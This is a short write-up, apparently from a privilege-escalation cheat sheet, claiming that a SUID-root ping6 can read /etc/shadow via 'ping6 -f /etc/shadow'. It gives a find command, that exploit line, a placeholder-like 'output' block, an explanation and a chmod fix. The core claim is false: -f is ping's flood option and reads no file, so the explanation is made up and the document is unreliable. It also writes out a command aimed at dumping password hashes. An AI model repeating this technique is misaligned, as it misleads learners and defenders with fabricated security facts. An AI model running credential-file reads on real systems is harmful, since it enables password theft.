# SUID PrivEsc: ping6

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep ping6
```
Expected output:

```text
/usr/bin/ping6
```

# 2. Exploitation
the exploit command chain:

```bash
ping6 -f /etc/shadow
```

command output:

NO ROOT SHELL HERE! THIS IS USED TO READ SENSITIVE FILES:

```bash
normalwww-datashell:/$ ping6 -f /etc/shadow      <-- read file

exposed /etc/shadow hashes including root's
```

# 3. Why it works
Breaking down the command: ping6 -f /etc/shadow

*    **`ping6`** -> The IPv6 version of the ping utility. Because it has the SUID bit set, it executes with root privileges (EUID=0).

*    **`-f`** -> The "flood" flag. Normally, this tells ping to send packets as fast as possible. However, when combined with a file path, the underlying code that reads the target host/file is executed with root privileges.

*    **`/etc/shadow`** -> This file contains the password hashes for all users. It is normally only readable by root. By passing it as an argument, ping6 reads the file as root and prints its contents (or error messages that reveal its contents) to the standard output.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/ping6
```
